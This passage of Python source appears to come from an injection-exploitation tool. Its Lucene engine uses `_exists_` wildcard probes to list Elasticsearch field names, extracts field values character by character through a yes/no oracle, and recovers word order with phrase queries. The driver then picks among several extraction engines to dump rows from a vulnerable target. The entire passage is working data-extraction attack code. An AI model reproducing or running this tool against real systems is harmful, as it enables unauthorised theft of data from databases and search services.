        field, pins, exclude = tgt[:3]
        tokens = tgt[3] if len(tgt) > 3 else []
        rx = LUCENE.wrap(body, end)
        if tokens:
            rx = f"({rx})&~({'|'.join(LUCENE.lit(t) for t in tokens)})"
        clause = f"{self._field(field)}:/{rx}/{self._pins(pins)}"
        if exclude:
            clause += f" AND NOT {self._field(field)}:({' OR '.join(self._quote(e) for e in exclude)})"
        return self._send(clause)

    def exists(self, field: str) -> bool:
        return self._send(f"_exists_:{self._field(field)}")

    FIELD_CHARS = "etaoinsrhdlucmfywgpbvkxqjz_.0123456789-ETAOINSRHDLUCMFYWGPBVKXQJZ"
    META = {"_id", "_index", "_source", "_routing", "_ignored", "_seq_no", "_version", "_primary_term",
            "_tier", "_doc_count", "_field_names", "_data_stream_timestamp", "_ignored_source"}

    def fields(self, _row=None) -> list[str]:
        """Enumerate mapped field names: `_exists_:prefix\\*` accepts escaped wildcards in field names."""
        if self.opts.fields:
            return list(self.opts.fields)
        if getattr(self, "_fields", None) is not None:
            return self._fields

        def has(pattern: str) -> bool:
            return self._send(f"_exists_:{self._field(pattern)}\\*") if pattern else True

        names: list[str] = []

        def walk(prefix: str, chars: str) -> None:
            if len(prefix) > 64:
                return
            if self.exists(prefix):
                names.append(prefix)
                self._progress("fields", ", ".join(names))
            for c in chars:
                if has(prefix + c):
                    walk(prefix + c, chars)

        def root() -> None:
            # only '*' works in field patterns, and patterns that can reach metadata fields (_doc_count...)
            # fail; so learn the character set per first letter with `r\\*c\\*`, then walk that subtree
            for r in self.FIELD_CHARS.replace("_", "").replace(".", ""):
                if has(r):
                    chars = "".join(c for c in self.FIELD_CHARS
                                    if self._send(f"_exists_:{self._field(r)}\\*{self._field(c)}\\*"))
                    walk(r, chars)

        output.info("enumerating field names with _exists_ wildcards")
        root()
        self._progress_clear("fields", ", ".join(names))
        names = [n for n in names if n not in self.META and not n.endswith(".keyword")
                 and not any(o.startswith(n + ".") and not o.endswith(".keyword") for o in names)]
        # (keep leaves; drop object parents, but a text field with a .keyword subfield is a leaf)
        self._fields = names or super().fields()
        output.info(f"fields: {', '.join(self._fields)}")
        return self._fields

    def num_ge(self, field: str, pins: dict, x: float) -> bool | None:
        lower = "*" if x == float("-inf") else (str(int(x)) if float(x).is_integer() else repr(x))
        return self._send(f"{self._field(field)}:[{lower} TO *]{self._pins(pins)}")

    def read_field(self, field: str, pins: dict, label: str) -> str:
        rf = self.resolve(field)
        val = self.read_prefix((rf, pins, []), label)
        if val:
            if rf != field or not self.test((field, pins, [], [val]), "", False):
                return val
            tokens = [val]  # analyzed text: collect every token of this document
            while len(tokens) < 256 and self.test((field, pins, [], tokens), "", False):
                tokens.append(self.read_prefix((field, pins, [], list(tokens)), f"{label}~{len(tokens)}"))
            return "~" + " ".join(self._order(field, pins, tokens))
        f, pin = self._field(field), self._pins(pins)
        for b in ("true", "false"):
            if self._send(f"{f}:{b}{pin}"):
                return b
        if self._send(f"{f}:[1000-01-01 TO 9999-12-31]{pin}"):
            # bare numbers in a date range are parsed as years, so bisect epoch ms rendered as ISO dates
            def iso(ms: float) -> str:
                ts = EPOCH + datetime.timedelta(milliseconds=int(ms))
                return ts.strftime("%Y-%m-%dT%H:%M:%S.") + f"{ts.microsecond // 1000:03d}Z"

            def ge(ms: float) -> bool:
                lower = "*" if ms == float("-inf") else iso(ms)
                return self._send(f"{f}:[{lower} TO *]{pin}")
            ms = self.read_number_with(ge, integer=True)
            if ms is not None:
                return iso(int(ms))
        num = self.read_number(field, pins)
        return num if num is not None else ""

    def _order(self, field: str, pins: dict, tokens: list[str]) -> list[str]:
        """Recover word order with phrase queries: "a b" matches when b directly follows a."""
        if len(tokens) < 2 or len(tokens) > 30:
            return tokens
        f, pin = self._field(field), self._pins(pins)
        nxt: dict[str, str] = {}
        for a in tokens:
            for b in tokens:
                if a != b and b not in nxt.values() and self._send(f"{f}:{self._quote(a + ' ' + b)}{pin}"):
                    nxt[a] = b
                    break
        starts = [t for t in tokens if t not in nxt.values()]
        if len(starts) != 1:
            return tokens  # repeated words or gaps: keep the unordered set
        out, cur = [], starts[0]
        while cur and cur not in out:
            out.append(cur)
            cur = nxt.get(cur)
        return out if len(out) == len(tokens) else tokens

    def key_field(self) -> str:
        if self._key:
            return self._key
        fields = self.session.get(f"{self.key}:fields") or self.fields()
        self.session.set(f"{self.key}:fields", fields)
        # the key must be an un-analyzed field: prefer identity-like names even when --fields narrows output
        for cand in KEY_PREFERENCE + fields:
            if cand != "_id" and (cand in fields or self.exists(cand)):
                rf = self.resolve(cand)
                if self.test((rf, {}, []), "", False):
                    self._key = rf
                    return rf
        raise RuntimeError("no regexp-searchable (keyword) field found; pass --fields")


# ---------------------------------------------------------------- driver

ENGINES = {"expr": ExprEngine, "where": WhereEngine, "field": FieldEngine, "lucene": LuceneEngine,
           "regex": RegexEngine, "where-time": WhereEngine}
ENGINE_ORDER = ["expr", "where", "field", "lucene", "regex", "where-time"]


def pick_engine(det: Detector, findings: list[Finding], opts: Options, session: Session | None) -> Engine | None:
    for name in ENGINE_ORDER:
        for f in findings:
            if f.engine == name:
                return ENGINES[name](det, f, opts, session)
    for f in findings:
        if f.technique == "boolean" and f.test and f.test.kind == "operator":
            eng = RegexEngine(det, f, opts, session)
            if eng.usable():
                return eng
    return None


def dump(det: Detector, findings: list[Finding], opts: Options,
         session: Session | None = None) -> tuple[str, list[str], list[dict]] | None:
    eng = pick_engine(det, findings, opts, session)
    if eng is None:
        output.warn("no finding supports data extraction")
        return None
    before = det.client.requests
    eng.tune()
    try:
        cols, rows = eng.dump()
    except RuntimeError as exc:
        output.error(str(exc))
        return None
    output.info(f"extracted {len(rows)} row(s) using the {eng.name} engine in {det.client.requests - before} requests")
    return eng.name, cols, rows
